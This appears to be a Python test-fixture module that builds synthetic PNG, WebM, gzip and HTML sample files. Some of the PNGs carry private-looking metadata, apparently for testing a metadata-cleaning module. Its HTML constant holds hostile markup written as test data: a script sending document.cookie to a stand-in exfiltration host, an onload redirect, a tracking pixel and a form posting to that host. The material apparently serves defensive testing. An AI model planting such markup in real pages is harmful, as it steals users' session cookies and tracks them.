from __future__ import annotations

import gzip
import random
import zlib
from typing import Final

from . import exif_clean

EBML: Final = b"\x1a\x45\xdf\xa3"
SEGMENT: Final = b"\x18\x53\x80\x67"
INFO: Final = b"\x15\x49\xa9\x66"
TRACKS: Final = b"\x16\x54\xae\x6b"
CLUSTER: Final = b"\x1f\x43\xb6\x75"
BLOCK_BYTES: Final = 64 * 1024
HTML_OPENING: Final = (
    b"<!doctype html><html><head><title>Untrusted proof</title>"
    b'<script>fetch("https://exfil.example.test/?c=" + document.cookie)</script></head>'
    b"<body onload=\"location='https://exfil.example.test/'\"><h1>Proof</h1>"
    b'<img src="https://tracker.example.test/pixel.gif">'
    b'<form action="https://exfil.example.test/post" method="post"><input name="q"></form><table>'
)
HTML_CLOSING: Final = b"</table></body></html>"


def png_chunk(kind: bytes, payload: bytes) -> bytes:
    return len(payload).to_bytes(4, "big") + kind + payload + zlib.crc32(kind + payload).to_bytes(4, "big")


def png(width: int, height: int, seed: int, *, metadata: bool = True) -> bytes:
    rng = random.Random(seed)
    rows = b"".join(b"\x00" + rng.randbytes(width * 3) for _ in range(height))
    header = width.to_bytes(4, "big") + height.to_bytes(4, "big") + b"\x08\x02\x00\x00\x00"
    extras = b""
    if metadata:
        extras = (
            png_chunk(b"tEXt", b"Author\x00Alba at a private desk")
            + png_chunk(b"iTXt", b"XML:com.adobe.xmp\x00\x00\x00\x00\x00<x:xmpmeta>private</x:xmpmeta>")
            + png_chunk(b"eXIf", b"MM\x00\x2a\x00\x00\x00\x08\x00\x00GPS-PRIVATE")
            + png_chunk(b"tIME", b"\x07\xea\x0c\x0a\x04\x00\x00")
        )
    compressed = zlib.compress(rows, 1)
    return (
        exif_clean.PNG_SIGNATURE
        + png_chunk(b"IHDR", header)
        + extras
        + png_chunk(b"IDAT", compressed)
        + png_chunk(b"IEND", b"")
    )


def _element(identifier: bytes, payload: bytes, *, wide: bool = False) -> bytes:
    size = b"\x01" + len(payload).to_bytes(7, "big") if wide else bytes((0x80 | len(payload),))
    return identifier + size + payload


def _cluster(index: int, payload: bytes) -> bytes:
    block = _element(b"\xa3", b"\x81\x00\x00\x80" + payload, wide=True)
    return _element(CLUSTER, _element(b"\xe7", index.to_bytes(4, "big")) + block, wide=True)


def webm(size: int, seed: int) -> bytes:
    rng = random.Random(seed)
    header = _element(
        EBML,
        _element(b"\x42\x86", b"\x01")
        + _element(b"\x42\xf7", b"\x01")
        + _element(b"\x42\xf2", b"\x04")
        + _element(b"\x42\xf3", b"\x08")
        + _element(b"\x42\x82", b"webm")
        + _element(b"\x42\x87", b"\x02")
        + _element(b"\x42\x85", b"\x02"),
    )
    info = _element(
        INFO, _element(b"\x2a\xd7\xb1", b"\x0f\x42\x40") + _element(b"\x4d\x80", b"qd") + _element(b"\x57\x41", b"qd")
    )
    video = _element(b"\xe0", _element(b"\xb0", b"\x01\x40") + _element(b"\xba", b"\x00\xf0"))
    track = _element(b"\xd7", b"\x01") + _element(b"\x73\xc5", b"\x01") + _element(b"\x83", b"\x01")
    tracks = _element(TRACKS, _element(b"\xae", track + _element(b"\x86", b"V_VP8") + video))
    overhead = len(_cluster(0, b""))
    remaining = size - len(header) - len(_element(SEGMENT, b"", wide=True)) - len(info) - len(tracks)
    count = -(-remaining // (overhead + BLOCK_BYTES))
    payload_bytes = remaining - count * overhead
    if count < 1 or payload_bytes < count:
        raise ValueError("WebM sample is too small for its container")
    share, extra = divmod(payload_bytes, count)
    clusters = [_cluster(index, rng.randbytes(share + (extra if index == count - 1 else 0))) for index in range(count)]
    return header + _element(SEGMENT, info + tracks + b"".join(clusters), wide=True)


def html_proof(size: int, seed: int) -> bytes:
    rows = [HTML_OPENING]
    used = len(HTML_OPENING) + len(HTML_CLOSING)
    index = 0
    while used < size:
        row = f"<tr><td>{seed}</td><td>check {index}</td><td>passed</td></tr>\n".encode()[: size - used]
        rows.append(row)
        used += len(row)
        index += 1
    return b"".join((*rows, HTML_CLOSING))


def bundle(size: int, seed: int) -> bytes:
    return gzip.compress(random.Random(seed).randbytes(size), compresslevel=0, mtime=0)
